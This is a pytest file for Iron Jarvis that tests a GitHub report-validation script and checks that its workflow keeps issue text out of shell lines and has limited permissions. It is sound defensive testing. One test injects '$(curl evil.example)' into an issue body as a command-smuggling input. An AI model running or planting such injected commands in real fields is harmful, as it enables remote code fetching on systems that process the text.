"""Problem reports, Phase 2d: the report check on GitHub.

``scripts/check_report.py`` passes a report exactly as Iron Jarvis fills it
in and fails one that was typed by hand or edited; the workflow
(``.github/workflows/report-check.yml``) never writes issue text into a shell
line and can only touch issues.
"""

from __future__ import annotations

import importlib.util
import json
import re
import subprocess
import sys
from pathlib import Path

import pytest
import yaml

from iron_jarvis.improve import problem_report as PR

ROOT = Path(__file__).resolve().parents[1]
SCRIPT = ROOT / "scripts" / "check_report.py"
WORKFLOW = ROOT / ".github" / "workflows" / "report-check.yml"

_spec = importlib.util.spec_from_file_location("check_report", SCRIPT)
CR = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(CR)


def _report(**kw) -> PR.Report:
    base = dict(tool="read_document", kind="harness", problem="harness.ValueError@documents.readers",
                count=4, days=7, version="1.615.0", os="Windows 11", build="installed app")
    base.update(kw)
    return PR.make_report(**base)


def rendered(report: PR.Report, *, fields: dict | None = None) -> str:
    """The body as GitHub renders the issue form: ``### label``, a blank
    line, the value."""
    f = {**report.fields(), **(fields or {})}
    return "\n\n".join(f"### {k}\n\n{v}" for k, v in f.items())


RELEASED = {"1.615.0", "1.614.0"}


def test_the_checker_reads_the_same_rules_as_the_app():
    assert tuple(CR.C["FIELDS"]) == PR.FIELDS
    assert CR.C["KIND_WORDS"] == PR.KIND_WORDS
    assert CR.C["PROBLEM_ALIASES"] == PR.PROBLEM_ALIASES
    assert (CR.C["MAX_COUNT"], CR.C["MAX_DAYS"]) == (PR.MAX_COUNT, PR.MAX_DAYS)
    for tool, kind, problem in [("read_file", "model", "model.no_such_file"), ("a", "harness", "harness.internal")]:
        assert CR.fingerprint(tool, kind, problem) == PR.fingerprint(tool, kind, problem)


@pytest.mark.parametrize("kw", [
    {},
    {"tool": "read_file", "kind": "model", "problem": "model.no_such_file", "count": 25},
    {"tool": "excel_live_edit", "kind": "missing", "problem": "missing.excel_function", "build": "from source"},
    {"kind": "harness", "problem": "harness.internal", "os": "Linux 6.8"},
])
def test_a_report_exactly_as_iron_jarvis_fills_it_in_passes(kw):
    r = _report(**kw)
    assert CR.check(r.title(), rendered(r), RELEASED) == (True, "")


@pytest.mark.parametrize(("change", "reason"), [
    (lambda r: (r.title(), rendered(r) + "\n\nAlso, please add dark mode!"), "not_the_form"),
    (lambda r: (r.title(), rendered(r).replace("### os\n\nWindows 11", "### os\n\nWindows 11\nmy name is Pat")), "not_the_form"),
    (lambda r: (r.title(), "Something broke, help"), "not_the_form"),
    (lambda r: (r.title(), rendered(r, fields={"tool": "mcp__evil__x"})), "field"),
    (lambda r: (r.title(), rendered(r, fields={"count": "lots"})), "field"),
    (lambda r: (r.title(), rendered(r, fields={"build": "my laptop"})), "field"),
    (lambda r: (r.title(), rendered(r, fields={"kind": "model", "problem": "model.made_up_shape"})), "unknown_problem"),
    (lambda r: (r.title(), rendered(r, fields={"count": "5"}).replace(r.fingerprint, "0123456789ab")), "fingerprint"),
    (lambda r: ("Please fix this", rendered(r)), "title"),
    (lambda r: (r.title(), rendered(r, fields={"version": "9.9.9"})), "version"),
])
def test_a_typed_or_edited_report_fails_with_its_reason(change, reason):
    title, body = change(_report())
    ok, why = CR.check(title, body, RELEASED)
    assert (ok, why) == (False, reason)
    assert why in CR.REASONS


def test_the_script_reads_only_its_environment_and_prints_one_line(tmp_path):
    r = _report()
    released = tmp_path / "released.txt"
    released.write_text("v1.615.0\nv1.614.0\n", encoding="utf-8")
    env = {"ISSUE_TITLE": r.title(), "ISSUE_BODY": rendered(r), "PATH": ""}
    got = subprocess.run([sys.executable, str(SCRIPT), "--released", str(released)], env=env,
                         capture_output=True, text=True, timeout=60)
    assert got.returncode == 0, got.stderr
    assert json.loads(got.stdout) == {"ok": True, "reason": ""}
    env["ISSUE_BODY"] += "\n\n$(curl evil.example)"
    got = subprocess.run([sys.executable, str(SCRIPT), "--released", str(released)], env=env,
                         capture_output=True, text=True, timeout=60)
    assert json.loads(got.stdout) == {"ok": False, "reason": "not_the_form"}


def test_the_workflow_never_puts_issue_text_in_a_shell_line_and_can_only_touch_issues():
    text = WORKFLOW.read_text(encoding="utf-8")
    flow = yaml.safe_load(text)
    assert flow["permissions"] == {"issues": "write", "contents": "read"}
    untrusted = re.compile(r"github\.event\.issue\.(title|body)|inputs\.(title|body)")
    for step in flow["jobs"]["check"]["steps"]:
        assert not untrusted.search(str(step.get("run", ""))), step.get("name")
        assert not untrusted.search(str(step.get("with", ""))), step.get("name")
    env_steps = [s for s in flow["jobs"]["check"]["steps"] if untrusted.search(str(s.get("env", "")))]
    assert [s.get("name") for s in env_steps] == ["Check the report"]
    checkout = flow["jobs"]["check"]["steps"][0]
    assert checkout["with"]["persist-credentials"] is False
    # Every reason the checker can give has its own sentence.
    failed = next(s for s in flow["jobs"]["check"]["steps"] if s.get("name") == "Failed")["run"]
    for reason in CR.REASONS:
        if reason != "not_the_form":
            assert f"{reason})" in failed, reason


def test_a_dry_run_changes_nothing():
    flow = yaml.safe_load(WORKFLOW.read_text(encoding="utf-8"))
    for step in flow["jobs"]["check"]["steps"]:
        if step.get("name") in ("Passed", "Failed"):
            assert step["if"].startswith("github.event_name == 'issues'"), step["name"]
